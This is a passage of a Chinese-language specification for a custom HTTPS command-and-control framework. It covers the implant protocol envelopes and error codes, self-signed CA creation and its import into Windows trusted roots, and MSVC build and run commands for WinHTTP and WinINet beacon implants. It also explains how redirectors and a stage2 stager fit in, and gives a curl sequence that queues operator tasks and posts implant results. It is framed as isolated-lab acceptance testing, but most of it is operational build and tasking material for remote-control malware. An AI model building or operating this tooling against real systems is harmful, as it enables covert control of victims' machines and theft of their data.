- **`POST <URI>/result`**：请求体是 `result` 信封：`v=1`、`type="result"`、`sid` 非空、`tid` 非空、`seq`、`total`、`enc`（`utf8`/`b64`/`json`，`json` 只允许 `total=1`）、`ts`、`rc`（0–4）、`err`（与 `rc` 同分类的大写短码，成功为 `E_OK`）、`data`。未收齐分片返回 `202` + `ack` 信封 `data={"received_chunks":n,"total":m}`；收齐返回 `200` + `ack` 信封 `data={"received":true,"task_state":"completed"}`（`rc≠0` 时 `task_state="failed"`，回执仍为 200）；同一任务完成后重复分片返回 200 + 实际终态（幂等，不重复执行）。
- **`error` 信封**：所有 4xx/503 响应体为 `error` 信封，字段 `v=1`、`type="error"`、`sid`（已知回显，否则 `""`）、`tid`（已知回显，否则 `""`）、`seq=0`、`total=1`、`enc="utf8"`、`ts`、`rc`（0–4，必填，与 `err` 同分类）、`err`（非 `E_OK` 的大写短码）、`data`（单行 UTF-8 说明字符串，≤256 字符，不含令牌原文与载荷）。不得用 200 承载错误。短码到状态码：`E_ARG`/`E_VERIFY`/`E_VERSION`/`E_TYPE`/`E_JSON` → 400；`E_AUTH`/`E_PERM` → 401（带 `WWW-Authenticate: Bearer realm="cskf"`，有令牌但不匹配时追加 `, error="invalid_token"`）；`E_NOT_FOUND` → 404；`E_FRAG` → 409；`E_TIMEOUT` → 409（仅任务租约过期/重投冲突或迟到结果；分片重组 120 秒超时只清理缓冲并将任务置 `failed`，不单独回 409）；`E_FRAME` → 413（请求体或单帧超过 `<MAX_FRAME>`，并关闭连接）；`E_RATE_LIMIT` → 429（带 `Retry-After`）；`E_INTERNAL` → 503。`E_NET` 只表示客户端本地网络错误，不产生 HTTP 响应。
- **操作端端点**：`POST <URI>/operator/tasks` 请求体是独立 JSON 对象 `{"sid","command","args","timeout_s"}`，成功 `201` + `Location: <URI>/operator/tasks/<TASK_ID>` + `{"tid","state":"pending"}`；`GET <URI>/operator/sessions` 返回 `200` 与未关闭会话列表；`GET <URI>/operator/tasks/<TASK_ID>` 返回 `200` 与任务字段全集及 `result`（未完成或 `expired` 为 `null`）；`GET <URI>/healthz` 无需鉴权，返回 `200` 与 `{"status":"ok","version":"1.0"}`。操作端 v1 与植入体共用 `<AUTH_TOKEN>`，靠路径前缀区分。
- **`rc` 与退出码**：`rc` 只取 0–4 分类值，与 D02 进程退出码数值一致：0 成功（`E_OK`）、1 参数错误（`E_ARG`、`E_NOT_FOUND`）、2 网络或远端不可用（`E_NET`、`E_TIMEOUT`、`E_RATE_LIMIT`、`E_INTERNAL`）、3 校验/编码/解析失败（`E_VERIFY`、`E_FRAME`、`E_JSON`、`E_VERSION`、`E_TYPE`、`E_FRAG`）、4 权限不足（`E_PERM`、`E_AUTH`）。不得把 Windows `GetLastError()` 或子进程原始退出码直接写进结果帧 `rc`。

本节的契约对齐要点是 **D03/D04 目标值**；现有实现卡与本目标的差异见 [协议差异对照与对齐表](../../知识库/网络流量/控制通道与远程任务/代码卡/server/协议差异对照与对齐表.md)（第 3 节逐项列出 95/96 与 01/145 的路径、Bearer、`<URI>`、`lease_seconds`、`max_attempts`、`?wait=`、429、分片重组、operator `/api/*` 实际差异，第 4 节说明 129 的 16 字节二进制信封与 D03/D04 的过渡）。植入体侧的统一入口与模块收敛见 [implant/植入体整合.md](../../知识库/网络流量/控制通道与远程任务/代码卡/implant/植入体整合.md)；在完成对齐与隔离靶场联调之前，第 7 节断言仅作文档核对。

## 6. 构建、启动与自签证书

以下命令默认在隔离靶场工作目录（相对路径 `./`）执行，不是仓库目录；生成的证书、配置、编译产物与日志均不提交。除 MSVC 构建外均以受控 Bash 会话为例；不要在 `set -x` 下运行含令牌的命令。

### 6.1 前置检查与令牌准备

```bash
openssl version          # 期望 OpenSSL 3.2+（命令按 3.5 手册核对）
curl --version           # 期望 curl 8.x
jq --version             # 期望 jq 1.7+
go version               # 期望 go1.22 或更高

# 在一次受控会话中生成 32 字符十六进制令牌（仅看长度，不回显值）；服务端、植入体与 curl 共用同一值
export CSKF_AUTH_TOKEN="$(openssl rand -hex 16)"
test "${#CSKF_AUTH_TOKEN}" -ge 16 && echo 'token length ok'
```

说明：`CSKF_AUTH_TOKEN` 只在当前实验会话有效；服务端与客户端不在同一会话时，用未入库的临时配置文件注入同一值，不复制令牌到命令行或文档。令牌长度 16–256、字符集 `[A-Za-z0-9._~-]`，缺失或格式非法时 01 卡退出 1（`E_ARG`）。

### 6.2 自签实验 CA 与服务端证书（OpenSSL 3.x，与 D04 第 9.5 节一致）

默认 `<C2_HOST>=127.0.0.1` 是 IP 字面量，证书 SAN 必须写 `IP:127.0.0.1`；若 `<C2_HOST>` 是主机名，把 `SAN` 改为 `DNS:<C2_HOST>`。`<TLS_CA>.key`、`<TLS_CA>.srl`、`<TLS_CERT>.csr` 按 D04 约定由占位路径加后缀得到（即 `./certs/ca.crt.key`、`./certs/ca.crt.srl`、`./certs/server.crt.csr`）。

```bash
# 隔离靶场工作目录
C2_HOST="127.0.0.1"                 # 替换为占位符 <C2_HOST> 的隔离靶场值
SAN="IP:${C2_HOST}"                 # <C2_HOST> 为主机名时改为 SAN="DNS:${C2_HOST}"
mkdir -p ./certs

# 1) 实验 CA：自签根证书与私钥（-noenc 替代 OpenSSL 3.0 起已弃用的 -nodes）
openssl req -x509 -newkey rsa:2048 -sha256 -days 3650 -noenc \
  -keyout "./certs/ca.crt.key" -out "./certs/ca.crt" \
  -subj "/CN=CSKF Lab Root CA" \
  -addext "basicConstraints=critical,CA:TRUE,pathlen:0" \
  -addext "keyUsage=critical,keyCertSign,cRLSign"

# 2) 服务端密钥与 CSR：CN 与 SAN 使用 <C2_HOST>，扩展按 D04 第 9.2 节
openssl req -new -newkey rsa:2048 -sha256 -noenc \
  -keyout "./certs/server.key" -out "./certs/server.crt.csr" \
  -subj "/CN=${C2_HOST}" \
  -addext "basicConstraints=critical,CA:FALSE" \
  -addext "keyUsage=critical,digitalSignature,keyEncipherment" \
  -addext "extendedKeyUsage=serverAuth" \
  -addext "subjectAltName=${SAN}"

# 3) 用实验 CA 签发服务端证书；-copy_extensions copy 把 CSR 的 SAN 等扩展复制到证书
openssl x509 -req -in "./certs/server.crt.csr" -sha256 -days 825 \
  -CA "./certs/ca.crt" -CAkey "./certs/ca.crt.key" -CAcreateserial \
  -copy_extensions copy -out "./certs/server.crt"

# 4) 校验链与服务器用途，并输出指纹供 tls_pin_sha256 使用
openssl verify -CAfile "./certs/ca.crt" -purpose sslserver "./certs/server.crt"
openssl x509 -in "./certs/server.crt" -noout -subject -fingerprint -sha256
openssl x509 -in "./certs/server.crt" -noout -fingerprint -sha256 \
  | sed 's/^.*=//; s/://g' | tr 'A-F' 'a-f'
```

预期输出：第 4 步首行 `./certs/server.crt: OK`；指纹行为 `sha256 Fingerprint=<大写冒号分隔十六进制>`；最后一条命令输出 64 位小写十六进制，可写入 `tls_pin_sha256`（不需要固定指纹时保持 `""`）。失败分支：`openssl verify` 返回非零表示链、有效期或 `sslserver` 用途不符，按校验失败处理（退出码分类 3，`E_VERIFY` 语义）；SAN 与 `<C2_HOST>` 不一致时 curl/01/02 会报证书或主机名校验失败。

权限与分发：

- 私钥仅当前用户可读：POSIX/Git Bash 下 `chmod 600 ./certs/server.key ./certs/ca.crt.key`；Windows 上把文件放在仅当前用户可访问的目录，或用 `icacls` 限制继承。`./certs/ca.crt.key` 只用于签发，不安装、不分发；分发到测试客户端的只有 `./certs/ca.crt`。
- **01 卡（WinHTTP）**：按 01 卡说明不读取 `tls_ca`，默认用 Windows 系统信任库校验服务端证书。隔离靶场需把测试 CA 导入当前用户的“受信任的根证书颁发机构”（按系统提示确认仅用于本次隔离靶场）：

  ```powershell
  Import-Certificate -FilePath .\certs\ca.crt -CertStoreLocation Cert:\CurrentUser\Root
  ```

  命令提示符可用 `certutil -user -addstore Root .\certs\ca.crt`。验证导入后 `Get-ChildItem Cert:\CurrentUser\Root | Where-Object { $_.Subject -eq 'CN=CSKF Lab Root CA' }` 能看到该证书。未导入时 01 在 TLS 阶段退出 3（`E_VERIFY`）。
- **curl**：使用 `--cacert "./certs/ca.crt"`，默认严格校验；不要使用 `-k`。若 Windows 的 curl 为 Schannel 构建且使用系统原生存储，可用 `--ca-native`（curl 8.2.0+）并依赖同一当前用户 Root 存储。未提供测试 CA 时 curl 退出 60（或 35/77），无 HTTP 状态码。
- **02 卡（WinINet）**：可直接设置 `CSKF_TLS_CA=./certs/ca.crt` 做严格校验；仅在隔离靶场且无法导入 CA 时显式使用 `CSKF_INSECURE=true` 或 `--insecure`，启动时记 `tls.insecure` WARN。
- **指纹固定**：`tls_pin_sha256` 固定服务端叶证书 DER 的 SHA-256；CA 轮换或证书重签后同步更新。与 `tls_ca` 同时配置时两项都必须通过。

### 6.3 自研服务端（R-C2X-95，已交付但当前为简化口径）与 TLS/healthz 临时探针

R-C2X-95 现以 [自研HTTPC2服务端.md](../../知识库/网络流量/控制通道与远程任务/代码卡/server/自研HTTPC2服务端.md) 卡内 `构建：` 为准：`go build -o c2server.exe 自研HTTPC2服务端.go`，再以 `CSKF_OPERATOR_TOKEN` 与 `CSKF_AGENT_TOKEN_SEED` 启动；它监听 `https://127.0.0.1:8443` 的**根路径**（无 `<URI>` 前缀），实现 `POST /register`、`GET /poll`、`POST /result`、`POST /task`、`GET /healthz`，但不实现 D04 的 `POST <URI>/poll` 信封、`<AUTH_TOKEN>` 单一 Bearer、`lease_seconds`/`max_attempts`/429/分片重组与 `/operator/*`，因此**不能直接对接 01 beacon 与第 7 节 curl 断言**（差异见 [协议差异对照与对齐表](../../知识库/网络流量/控制通道与远程任务/代码卡/server/协议差异对照与对齐表.md)）。下表的临时 Go 探针只用于验证本章节生成的自签证书、TLS 监听和 `/api/v1/healthz` 200；它不实现任何业务端点，不能当作服务端使用。

临时文件 `healthz_probe.go`（Go 1.22+，只用标准库；环境变量与默认值按 D02）：

```go
// healthz_probe.go —— 仅用于 R-C2X-95 交付前自检自签证书、TLS 监听与 /healthz。
// 不实现 /register、/poll、/result 或操作端接口，不得替代 R-C2X-95。
package main

import (
	"crypto/tls"
	"fmt"
	"log"
	"net/http"
	"os"
)

func envOr(key, def string) string {
	if v := os.Getenv(key); v != "" {
		return v
	}
	return def
}

func main() {
	// 默认值对应 D02 的隔离靶场回环配置；部署时通过 CSKF_* 覆盖。
	host := envOr("CSKF_LISTEN_HOST", "127.0.0.1")
	port := envOr("CSKF_C2_PORT", "8443")
	uri := envOr("CSKF_URI", "/api/v1")
	cert := envOr("CSKF_TLS_CERT", "./certs/server.crt")
	key := envOr("CSKF_TLS_KEY", "./certs/server.key")

	mux := http.NewServeMux()
	// 与 D04 第 7.4 节一致：GET <URI>/healthz 无需鉴权，固定返回 JSON。
	mux.HandleFunc(uri+"/healthz", func(w http.ResponseWriter, r *http.Request) {
		if r.Method != http.MethodGet {
			w.WriteHeader(http.StatusMethodNotAllowed)
			return
		}
		w.Header().Set("Content-Type", "application/json; charset=utf-8")
		fmt.Fprint(w, `{"status":"ok","version":"1.0"}`)
	})

	srv := &http.Server{
		Addr:    host + ":" + port,
		Handler: mux,
		TLSConfig: &tls.Config{
			MinVersion: tls.VersionTLS12, // D04 第 9.1 节：最低 TLS 1.2，优先 TLS 1.3
			MaxVersion: tls.VersionTLS13,
			NextProtos: []string{"h2", "http/1.1"},
		},
	}
	log.Printf("healthz probe listening on https://%s%s/healthz", srv.Addr, uri)
	log.Fatal(srv.ListenAndServeTLS(cert, key))
}
```

启动探针（在已设置 `CSKF_AUTH_TOKEN` 的受控 Bash 会话；探针本身不读取令牌）：

```bash
# 前台运行，Ctrl+C 停止；也可用同一环境另开终端做 curl 自检
CSKF_TLS_CERT=./certs/server.crt CSKF_TLS_KEY=./certs/server.key go run healthz_probe.go
```

预期日志：`healthz probe listening on https://127.0.0.1:8443/api/v1/healthz`；随后章节 7.1 的 healthz curl 返回 200。此时 01 卡对 `/register` 会得到 404 并以退出码 1（`E_NOT_FOUND`）结束，可据此确认 TLS 信任已通过、但仅探针在监听而无业务端点；若在 TLS 阶段退出 3（`E_VERIFY`），说明证书未被信任或主机名不匹配。上述为探针的描述性预期，未在靶场运行。

### 6.4 植入体（R-C2X-01，已交付）构建与启动

按 01 卡说明把卡内完整源码保存为 `HTTP轮询WinHTTP.cpp`（UTF-8 无 BOM），在“VS 2022 x64 Native Tools 命令提示符”或等价的 x64 MSVC 开发者命令提示符中构建（命令以 01 卡内 `构建：` 行为准）：

```bat
cl /nologo /EHsc /std:c++17 /utf-8 /DUNICODE /D_UNICODE /DCSKF_C2_HOST_DEFAULT=\"127.0.0.1\" /DCSKF_C2_PORT_DEFAULT=8443 HTTP轮询WinHTTP.cpp winhttp.lib shlwapi.lib
```

预期生成 `HTTP轮询WinHTTP.exe`，`cl` 返回 0；编译产物不提交。运行（在已导出 `CSKF_AUTH_TOKEN` 的受控 Bash 中，令牌从环境继承）：

```bash
./HTTP轮询WinHTTP.exe --c2-host 127.0.0.1 --c2-port 8443 --uri /api/v1 \
  --beacon-interval 60 --jitter 20 --max-frame 1048576 --max-polls 3 2>beacon.jsonl
```

预期行为与退出码：

- 与符合 D04 目标的服务端联调时（目标值，文档核对，未在隔离靶场执行）：启动或会话失效时 `register.ok`；每轮 `/poll` 为空记 `poll.empty`，有任务记 `task.recv` 并在 `result.ok` 后继续；完成 3 轮 `/poll` 后退出 0。`echo` 任务返回 `rc=0`、`err=E_OK`，其他命令由骨架返回 `rc=1`、`err=E_ARG`。当前 95 简化口径不匹配，直连时 `/register` 虽可返回 200 但 `/poll` 收到 404 或 401（`E_AUTH`），须先按对齐表完成服务端对齐。
- 仅运行探针时：TLS 通过后 `/register` 得 404，01 按 `E_NOT_FOUND` 立即退出 1；未导入测试 CA 时在 TLS 阶段退出 3（`E_VERIFY`）。
- 令牌缺失或非法退出 1（`E_ARG`）；服务端 401 退出 4（`E_AUTH`）；连续 5 次网络失败退出 2（`E_NET`/`E_TIMEOUT`）；Ctrl+C 在休眠分片边界退出 0。01 卡不读取 `log_file`/`log_level`，JSON Lines 日志固定写 `stderr`。
- 可选替换：用 R-C2X-02（WinINet）时，按 02 卡把源码保存为 `beacon_wininet.cpp`，构建 `cl /nologo /std:c++17 /EHsc /W4 /utf-8 /DUNICODE /D_UNICODE beacon_wininet.cpp /link wininet.lib crypt32.lib`，以 `CSKF_AUTH_TOKEN` 与 `CSKF_TLS_CA=./certs/ca.crt` 运行 `./beacon_wininet.exe --once` 做单次验收；02 只发单分片结果。

### 6.5 可选重定向器与 stager 的接入顺序

先完成 01 直连 D04 兼容服务端的核心验收，再接入可选卡。R-C2X-97 与 R-C2X-100 已交付（文档核对），构建/校验命令以其卡内为准（97 卡用 `nginx -t` 校验 stream 配置；100 卡用其卡内的 `wrangler` 干跑校验）。接入约定：

- 重定向器只过滤或透传，不改变 D03 信封字段与 D04 路径；`/register`、`/poll`、`/result`、`/operator/*`、`/healthz` 均位于 `<URI>` 前缀下。
- 客户端可见的 `<C2_HOST>` 必须与证书 SAN 及 SNI 一致。使用 97 透传时，97 的 `<C2_UPSTREAM>` 指向 95 的 `<C2_HOST>:<C2_PORT>`，客户端连接 97 的监听地址；实验室可用 hosts 映射或隔离网段 DNS 让 `<C2_HOST>` 指向重定向器，不新增占位符。使用 100 时，其 `ALLOWED_HOST`/`UA_TOKEN`/`URI_PREFIX` 按卡内占位符设置，回源地址为 95 的 HTTPS 监听。
- 01 卡按 `c2_host`、`c2_port`、`uri` 拼接请求地址，不读取 `<API_BASE>`；支持 `api_base` 的卡在经重定向器时把 `api_base` 设为重定向器地址（D02 第 2.2 节）。
- R-C2X-69 已交付（文档核对）；其 stage2 下载是独立载荷获取步骤，D04 v1 没有 stage2 端点，需由独立静态文件服务提供并校验 `<EXPECTED_SHA256>`；不要把它并入 `/poll` 或 `/result`。

## 7. 验收断言与 curl 自检序列

### 7.1 验收断言

**证据状态：文档核对，未在隔离靶场执行。** 下表 A1–A17 与 7.2 节的 curl 序列均为按 D03/D04 写定的目标断言；当前 95/96/145 尚未完成协议对齐（见 [协议差异对照与对齐表](../../知识库/网络流量/控制通道与远程任务/代码卡/server/协议差异对照与对齐表.md)），因此不附任何运行时输出、不声称断言已通过。

每条断言同时列出预期 HTTP 状态码、关键字段与进程退出码。`curl` 默认对 4xx/5xx 仍退出 0（需要非零退出时用 `--fail-with-body` 得到 22），因此验收以 `-w '%{http_code}'` 和 `jq -e` 断言为准；01 卡的退出码按 D02 为 0–4。

| 编号 | 动作与条件 | 预期状态码、字段与退出码 |
| --- | --- | --- |
| A1 | 启动 95（或临时 `healthz_probe.go`），`GET <URI>/healthz`，不带令牌 | HTTP 200；`Content-Type: application/json; charset=utf-8`；响应体 `{"status":"ok","version":"1.0"}`；curl 退出 0 |
| A2 | `POST <URI>/register`，独立 JSON 对象 + `Authorization: Bearer <AUTH_TOKEN>` + JSON 媒体类型 | HTTP 200；响应 `v=1`、`sid` 为 16 位小写十六进制、`interval=60`、`jitter=20`、`max_frame=1048576`、`lease_seconds=60`、`server_ts` 为整数；curl 退出 0；01 日志 `register.ok` |
| A3 | `POST <URI>/poll`，`beacon` 信封（`sid` 已注册、`tid=""`、`seq=0`、`total=1`、`enc="json"`），服务端队列为空 | HTTP 204；无响应体、无 `Content-Type`、无 `Content-Length`；curl 退出 0；01 日志 `poll.empty`（`rc=0`），`--max-polls 1` 时退出 0 |
| A4 | `POST <URI>/operator/tasks`，体为 `{"sid","command":"echo","args":["lab"],"timeout_s":30}` | HTTP 201；响应头 `Location: <URI>/operator/tasks/<TASK_ID>`；响应体 `{"tid":"<16 位小写十六进制>","state":"pending"}`；curl 退出 0 |
| A5 | 与上一次成功 `/poll` 间隔达到 `poll_min_gap_s = max(1, floor(interval/2))`（`interval=60` 时为 30 秒），或重新 `register` 复位后，再 `POST <URI>/poll` 发送同一 `beacon` | HTTP 200；`task` 信封 `v=1`、`type="task"`、`sid` 等于当前会话、`tid` 等于 A4 的 `<TASK_ID>`、`seq=0`、`total=1`、`enc="json"`，`data.command="echo"`、`data.args=["lab"]`、`data.timeout_s=30`；curl 退出 0；01 日志 `task.recv` |
| A6 | `POST <URI>/result`，单分片 `result` 信封：`seq=0`、`total=1`、`enc="utf8"`、`rc=0`、`err="E_OK"`、`data="lab"` | HTTP 200；`ack` 信封 `v=1`、`type="ack"`、`sid`/`tid` 回显、`seq=0`、`total=1`、`enc="json"`，`data={"received":true,"task_state":"completed"}`；curl 退出 0；01 日志 `result.ok`，达到 `--max-polls` 后进程退出 0 |
| A7 | `GET <URI>/operator/tasks/<TASK_ID>` 与 `GET <URI>/operator/sessions`（带 Bearer） | 任务接口 HTTP 200：`task.state="completed"`、`task.attempts=1`、`task.rc=0`、`task.err="E_OK"`、`task.result_bytes=3`、`task.result_sha256=a51146d38077ff992eba84cf1d5e9b249073503eb74868699016153b031a38f7`、`result.enc="utf8"`、`result.data="lab"`；会话接口 HTTP 200：`sessions` 含该 `sid`，`state="active"`、`interval=60`、`jitter=20`；curl 退出 0 |
| A8 | 第二任务多分片（`enc="b64"`）：`POST <URI>/result` 先发 `seq=0,total=2,data="Q1NLRg=="`，再发 `seq=1,total=2,data="TFdQ"`，两片 `rc=0`、`err="E_OK"` | 第一片 HTTP 202 + `ack` 信封 `data={"received_chunks":1,"total":2}`；第二片 HTTP 200 + `ack` 信封 `data={"received":true,"task_state":"completed"}`；查任务 `result.enc="b64"`、`task.result_bytes=7`、`task.result_sha256=60007b95080227bbf1aa94f619a08c9cc8c8fa76673f550bee372a9008c94064`；完成后重复任一片返回 HTTP 200 + `ack` 实际终态（幂等，不重复执行）；curl 退出 0 |
| A9 | 负向 401：不带 `Authorization` 调 `/register` 或 `/poll`；另可用与 `<AUTH_TOKEN>` 不匹配的令牌调 `/operator/sessions` | HTTP 401；响应头 `WWW-Authenticate: Bearer realm="cskf"`（有令牌但不匹配时追加 `, error="invalid_token"`）；响应体为 `error` 信封 `type="error"`、顶层 `rc=4`、`err="E_AUTH"`、`data` 为单行说明；01 退出 4（`E_AUTH`）；curl 退出 0（未加 `--fail-with-body`）或 22（加时） |
| A10 | 负向 429：在一次成功 `/poll` 后，间隔小于 `poll_min_gap_s`（`interval=60` 时为 30 秒）立即再次 `/poll` | HTTP 429；响应头 `Retry-After` 为 1–30 的整数秒；`error` 信封 `rc=2`、`err="E_RATE_LIMIT"`；01 记 `poll.rate_limited`，按 `Retry-After` 或退避等待后继续，不立即退出；curl 退出 0 或 22 |
| A11 | 负向 409 分片：对已投递（`leased`）的任务发一条 `result` 信封，令 `enc="json"` 且 `total=2`（或 `seq=2,total=2`、分片头部不一致） | HTTP 409；`error` 信封 `rc=3`、`err="E_FRAG"`；不建立/不交付该缓冲，不改变任务状态；01 收到 `total>1` 的 `task` 时退出 3（`E_FRAG`）；curl 退出 0 或 22 |
| A12 | 负向 409 租约超时（可选，测试时把服务端 `<LEASE_SECONDS>` 临时设为 3）：任务经 `/poll` 投递后不返回结果，待租约到期并按 `<MAX_ATTEMPTS>=3` 重投至 `expired`，再迟发 `/result` | 任务终态 `state="expired"`、`task.rc=2`、`task.err="E_TIMEOUT"`；迟到结果 HTTP 409 + `error` 信封 `rc=2`、`err="E_TIMEOUT"`；此后 `/poll` 不再下发该 `tid`。注意：分片重组 120 秒超时只清理缓冲并把任务置 `failed`（`task.rc=2`、`task.err="E_TIMEOUT"`），不单独回 409 |
| A13 | 负向 413 帧超限：`POST <URI>/register`（或 `/result`）发送超过 `<MAX_FRAME>` 的请求体，例如 1100000 字节（大于 1048576） | HTTP 413；`error` 信封 `rc=3`、`err="E_FRAME"`；连接关闭；01 待发信封超过 `<MAX_FRAME>` 时退出 3（`E_FRAME`）；curl 退出 0 或 22（若服务端先断连可能为 56） |
| A14 | 负向 404：带有效令牌 `GET <URI>/operator/tasks/0000000000000000`；或访问未定义路径；或用未注册 `sid` 调 `/poll` | HTTP 404；`error` 信封 `rc=1`、`err="E_NOT_FOUND"`；01 的 `/poll` 遇 404 清空 `sid` 并退避重新 `/register`，连续 5 次仍 404 退出 1（`E_NOT_FOUND`）；curl 退出 0 或 22 |
| A15 | 负向 400 字符集/BOM：先重新 `register` 复位轮询间隔，再向 `/poll` 发送带 UTF-8 BOM 的 JSON 或畸形 JSON；再发 `Content-Type: text/plain` 的请求 | BOM/畸形 JSON：HTTP 400 + `error` 信封 `rc=3`、`err="E_JSON"`；非 JSON 媒体类型：HTTP 400 + `error` 信封 `rc=3`、`err="E_TYPE"`；01 配置或响应带 BOM/非法 JSON 时退出 3（`E_JSON`）；curl 退出 0 或 22 |
| A16 | 断网退避重连：01 循环模式（不写 `--max-polls` 或写 0）运行中停止服务端，或阻断到 `<C2_PORT>` 的连接；保持若干轮后恢复服务端 | 失败期间 01 日志出现 `poll.error`/`register.error`，`rc=2`、`err` 为 `E_NET` 或 `E_TIMEOUT`；重连等待依次约 2、4、8、16、32 秒（上限 60 秒）；连续 5 次失败后退出 2（`fatal`，`E_NET`/`E_TIMEOUT`）；若 5 次内恢复，下一轮 `/poll` 成功且继续使用原 `sid`（`poll.empty` 或 `task.recv`），无需重启进程；02 循环模式瞬时错误退避 1、2、4、…、上限 30 秒，退出码 2 |
| A17 | 证书不受信：在导入 01 所需信任库前，用 01 直连自签服务端；用 curl 不提供 `--cacert` 访问；用 02 默认严格模式直连（不使用 `CSKF_TLS_CA` 与 `CSKF_INSECURE`） | 01 退出 3，`E_VERIFY`（`register.error`/`poll.error`，WinHTTP `ERROR_WINHTTP_SECURE_FAILURE`）；curl 退出 60（叶证书不受信；CA 文件不可读为 77，握手错误可能为 35），无 HTTP 状态码；02 退出 3，`E_VERIFY`（WinInet 12045/12038/12037 等），仅显式 `<INSECURE>=true` 时记 `tls.insecure` WARN 并继续 |

### 7.2 curl 自检序列（占位符与环境变量，不写真实令牌）

**证据状态：文档核对，未在隔离靶场执行。** 以下命令仅为对齐后服务端的待执行自检脚本，未采集实际响应；如与当前 95/96/145 实际卡对接，先按对齐表完成路径、鉴权与信封对齐。

在已导出 `CSKF_AUTH_TOKEN` 且服务端已用同一令牌启动的受控 Bash 中执行；`AUTH` 数组只在内存中保存令牌。不要开启 `set -x`，不要把终端记录或日志提交入库。

```bash
# 0) 公共变量：占位符取隔离靶场默认值；令牌必须已存在于环境变量
export CSKF_AUTH_TOKEN="${CSKF_AUTH_TOKEN:?set CSKF_AUTH_TOKEN in this shell first}"
C2_HOST="${CSKF_C2_HOST:-127.0.0.1}"
C2_PORT="${CSKF_C2_PORT:-8443}"
URI="${CSKF_URI:-/api/v1}"
BASE="https://${C2_HOST}:${C2_PORT}${URI}"
CA="${CSKF_TLS_CA:-./certs/ca.crt}"
AUTH=(-H "Authorization: Bearer ${CSKF_AUTH_TOKEN}")
JSON=(-H 'Content-Type: application/json; charset=utf-8')
post() { curl -sS --cacert "$CA" "${AUTH[@]}" "${JSON[@]}" --data-binary "$2" -o "$3" -w 'HTTP %{http_code}\n' "$BASE$1"; }
get()  { curl -sS --cacert "$CA" "${AUTH[@]}" -o "$2" -w 'HTTP %{http_code}\n' "$BASE$1"; }
```

```bash
# A1：健康检查 → HTTP 200，{"status":"ok","version":"1.0"}，curl 退出 0
curl -sS --cacert "$CA" -w '\nHTTP %{http_code}\n' "$BASE/healthz"

# A2：注册（独立 JSON，不是信封）→ HTTP 200；记录 sid
post "/register" '{"v":1,"implant_id":"imp-lab-0001","hostname":"lab-win01","username":"labuser","os":"windows","arch":"x64","pid":4321,"interval":60,"jitter":20}' register.json
jq -e '.v==1 and (.sid|test("^[0-9a-f]{16}$")) and .interval==60 and .jitter==20 and .max_frame==1048576 and .lease_seconds==60 and (.server_ts|type=="number")' register.json
SID="$(jq -r .sid register.json)"

# 构造 beacon 信封（ts 为示例 Unix 毫秒；服务端不据此鉴权）
BEACON="$(jq -nc --arg sid "$SID" '{v:1,type:"beacon",sid:$sid,tid:"",seq:0,total:1,enc:"json",ts:1797897616000,data:{status:"idle",load:0,last_rc:0}}')"

# A3：空队列轮询 → HTTP 204，响应体为空
post "/poll" "$BEACON" poll.out
test ! -s poll.out && echo 'A3 204 body empty: ok'

# A10：成功轮询后立即再次 /poll（间隔小于 30 秒）→ HTTP 429 + Retry-After + E_RATE_LIMIT
curl -sS --cacert "$CA" "${AUTH[@]}" "${JSON[@]}" --data-binary "$BEACON" \
  -D headers429.txt -o resp429.json -w 'HTTP %{http_code}\n' "$BASE/poll"
grep -i '^retry-after:' headers429.txt
jq -e '.type=="error" and .rc==2 and .err=="E_RATE_LIMIT"' resp429.json

# A4：操作端入队 echo 任务 → HTTP 201 + Location + {"tid":"<16hex>","state":"pending"}
post "/operator/tasks" "$(jq -nc --arg sid "$SID" '{sid:$sid,command:"echo",args:["lab"],timeout_s:30}')" task_created.json
jq -e '.state=="pending" and (.tid|test("^[0-9a-f]{16}$"))' task_created.json
TID="$(jq -r .tid task_created.json)"

# A5：重新注册（同一 implant_id 复用 sid，且把 last_poll_at 置 0）后立即 /poll → HTTP 200 + task 信封
post "/register" '{"v":1,"implant_id":"imp-lab-0001","hostname":"lab-win01","username":"labuser","os":"windows","arch":"x64","pid":4321,"interval":60,"jitter":20}' register2.json
jq -e --arg sid "$SID" '.sid==$sid and .interval==60 and .jitter==20' register2.json
post "/poll" "$BEACON" task.json
jq -e --arg sid "$SID" --arg tid "$TID" '.v==1 and .type=="task" and .sid==$sid and .tid==$tid and .seq==0 and .total==1 and .enc=="json" and .data.command=="echo" and .data.args==["lab"] and .data.timeout_s==30' task.json

# A11：非法分片（enc=json 且 total=2）→ HTTP 409 + E_FRAG；任务不被交付
post "/result" "$(jq -nc --arg sid "$SID" --arg tid "$TID" '{v:1,type:"result",sid:$sid,tid:$tid,seq:0,total:2,enc:"json",ts:1797897617000,rc:0,err:"E_OK",data:{}}')" frag409.json
jq -e '.type=="error" and .rc==3 and .err=="E_FRAG"' frag409.json

# A6：单分片结果 → HTTP 200 + ack completed（01 卡 echo 骨架输出为 "lab"，3 字节）
post "/result" "$(jq -nc --arg sid "$SID" --arg tid "$TID" '{v:1,type:"result",sid:$sid,tid:$tid,seq:0,total:1,enc:"utf8",ts:1797897617100,rc:0,err:"E_OK",data:"lab"}')" ack_single.json
jq -e --arg sid "$SID" --arg tid "$TID" '.v==1 and .type=="ack" and .sid==$sid and .tid==$tid and .seq==0 and .total==1 and .enc=="json" and .data.received==true and .data.task_state=="completed"' ack_single.json

# A7：操作端查看任务终态与会话列表
get "/operator/tasks/$TID" task_view.json
jq -e '.v==1 and .task.state=="completed" and .task.attempts==1 and .task.rc==0 and .task.err=="E_OK" and .task.result_bytes==3 and .task.result_sha256=="a51146d38077ff992eba84cf1d5e9b249073503eb74868699016153b031a38f7" and .result.enc=="utf8" and .result.data=="lab"' task_view.json
get "/operator/sessions" sessions.json
jq -e --arg sid "$SID" '.v==1 and ([.sessions[] | select(.sid==$sid and .state=="active" and .interval==60 and .jitter==20)] | length)==1' sessions.json
```

```bash
# A8：第二任务，两片 b64 结果（载荷 CSKF + LWP = 7 字节）
post "/operator/tasks" "$(jq -nc --arg sid "$SID" '{sid:$sid,command:"echo",args:["CSKF","LWP"],timeout_s:30}')" task2_created.json
TID2="$(jq -r .tid task2_created.json)"
post "/register" '{"v":1,"implant_id":"imp-lab-0001","hostname":"lab-win01","username":"labuser","os":"windows","arch":"x64","pid":4321,"interval":60,"jitter":20}' register3.json >/dev/null
post "/poll" "$BEACON" task2.json
jq -e --arg sid "$SID" --arg tid "$TID2" '.type=="task" and .sid==$sid and .tid==$tid' task2.json

# 第 1 片 → HTTP 202 + received_chunks=1,total=2
